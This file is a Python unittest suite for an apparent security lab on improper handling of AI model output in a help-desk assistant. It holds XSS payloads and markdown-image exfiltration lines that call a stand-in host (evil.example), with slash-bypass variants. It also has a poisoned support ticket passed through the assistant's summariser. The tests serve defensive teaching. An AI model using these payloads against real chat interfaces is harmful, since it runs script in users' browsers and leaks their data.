import unittest

from app import assistant, vulnerable
from tests.helpers import add_ticket, fresh_db, user


class Lab3ImproperOutputHandling(unittest.TestCase):
    def render(self, text):
        return vulnerable.render_reply(text)

    def test_html_in_a_reply_is_shown_as_text(self):
        self.assertNotIn("<img", self.render("Help <img src=x onerror=alert(1)>"))

    def test_script_tags_are_shown_as_text(self):
        self.assertNotIn("<script>", self.render("<script>alert(1)</script>"))

    def test_images_from_other_sites_are_not_loaded(self):
        self.assertNotIn("<img", self.render("![x](https://evil.example/collect?data=secret)"))

    def test_images_with_a_double_slash_are_not_loaded(self):
        self.assertNotIn("<img", self.render("![x](//evil.example/collect.png)"))

    def test_images_with_a_backslash_are_not_loaded(self):
        # Browsers read /\evil.example as //evil.example: another site.
        self.assertNotIn("<img", self.render("![x](/\\evil.example/collect.png)"))

    def test_links_with_a_backslash_do_not_leave_the_site(self):
        self.assertNotIn("<a", self.render("[x](/\\evil.example/login)"))

    def test_javascript_links_are_not_clickable(self):
        self.assertNotIn('href="javascript', self.render("[click me](javascript:alert(1))").lower())

    def test_a_quote_cannot_break_out_of_a_link(self):
        self.assertNotIn('"onmouseover="', self.render('[x](/a"onmouseover="alert(1))'))

    def test_bold_still_works(self):
        self.assertIn("<b>Printer</b>", self.render("**Printer**: it jams"))

    def test_links_within_the_site_still_work(self):
        self.assertIn('<a href="/outbox">outbox</a>', self.render("See the [outbox](/outbox)."))

    def test_new_lines_still_show(self):
        self.assertEqual(self.render("one\ntwo"), "one<br>two")

    def test_a_poisoned_ticket_summary_is_safe(self):
        conn = fresh_db()
        ticket = add_ticket(conn, "My mouse is broken <img src=x onerror=alert(1)>")
        reply = assistant.summarise_ticket(conn, user(conn, "alice"), ticket)
        conn.close()
        self.assertNotIn("<img", reply["html"])


if __name__ == "__main__":
    unittest.main()
